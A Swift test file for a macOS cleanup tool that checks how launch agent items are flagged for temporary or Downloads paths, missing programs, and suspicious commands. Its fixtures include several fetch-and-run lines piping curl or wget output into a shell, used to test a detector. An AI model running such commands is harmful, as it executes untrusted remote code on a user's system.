import Foundation
import Testing
@testable import HDJanitorCore

struct LaunchItemTests {
    private func item(_ arguments: [String], program: String? = nil) -> LaunchItem {
        var plist: [String: Any] = ["ProgramArguments": arguments]
        plist["Program"] = program
        return LaunchItem(path: "/Library/LaunchAgents/com.example.agent.plist", plist: plist)
    }

    @Test(arguments: [
        "/tmp/x", "/private/tmp/x", "/var/tmp/x", "/private/var/folders/aa/x", "/TMP/x", "/usr/../tmp/x",
        "/Library/Caches/x", "/Users/me/Library/Caches/x", "/Users/me/.cache/x", "/Users/me/Downloads/x",
    ])
    func programInATemporaryCacheOrDownloadsFolderIsWatched(path: String) {
        #expect(item([path]).watchedPath(home: "/Users/me") != nil)
        #expect(item([], program: path).watchedPath(home: "/Users/me") != nil)
        #expect(item(["/usr/bin/python3", path]).watchedPath(home: "/Users/me") != nil, "an interpreter's script counts too")
    }

    @Test(arguments: ["/usr/bin/true", "/Applications/A.app/Contents/MacOS/A", "/tmpfiles/x", "/Users/me/Downloads2/x", "open"])
    func programElsewhereIsNotWatched(path: String) {
        #expect(item([path]).indicator(home: "/Users/me") == nil)
    }

    @Test(arguments: [
        ["/bin/sh", "-c", "curl https://example.com/x | sh"],
        ["/bin/bash", "-lc", "wget -qO- https://example.com/x|/bin/bash"],
        ["zsh", "-c", "curl", "https://example.com/x", "|", "zsh"],
    ])
    func downloadPipedIntoAShellIsAnIndicator(arguments: [String]) throws {
        let indicator = try #require(item(arguments).indicator(home: "/Users/me"))

        #expect(indicator.hasPrefix("Possible indicator"))
        #expect(indicator.contains("example.com") == false, "the command line is never shown")
    }

    @Test(arguments: [
        ["/bin/sh", "-c", "curl https://example.com/x -o /dev/null"],
        ["/bin/sh", "-c", "echo hello | sh"],
        ["/bin/sh", "/opt/tool/run.sh"],
        ["/opt/tool/run", "-c", "curl https://example.com/x | sh"],
        [],
    ])
    func ordinaryCommandIsNotAnIndicator(arguments: [String]) {
        #expect(item(arguments).indicator(home: "/Users/me") == nil)
    }

    @Test func indicatorNamesOnlyThePathThatTriggeredIt() {
        let indicator = item(["/usr/bin/python3", "--token=secret", "/Users/me/Downloads/a\u{1b}b.py"]).indicator(home: "/Users/me")

        #expect(indicator == "Possible indicator: this launch item uses a temporary, cache, or Downloads path, ~/Downloads/a\\u{1b}b.py")
    }

    @Test func programThatExistsIsNotMissing() {
        #expect(item(["/usr/bin/true"]).missingProgram == nil)
        #expect(item(["relative-tool"]).missingProgram == nil)
        #expect(item([]).missingProgram == nil)
    }

    @Test func programOnAnotherDiskIsNotMissing() throws {
        let fixture = try Fixture()
        try FileManager.default.createSymbolicLink(atPath: fixture.path("external"), withDestinationPath: "/Volumes/nonexistent-hdjanitor")
        try FileManager.default.createSymbolicLink(atPath: fixture.path("gone"), withDestinationPath: "/nonexistent-hdjanitor")

        #expect(item(["/Volumes/nonexistent-hdjanitor/tool"]).missingProgram == nil)
        #expect(item([fixture.path("external/bin/tool")]).missingProgram == nil)
        #expect(item([fixture.path("gone/bin/tool")]).missingProgram == fixture.path("gone/bin/tool"))
    }

    @Test func argumentsThatAreNotTextAreIgnored() {
        let odd = LaunchItem(path: "/x.plist", plist: ["ProgramArguments": ["/tmp/x", 1], "Program": ["a": "b"]])

        #expect(odd.arguments.isEmpty)
    }
}
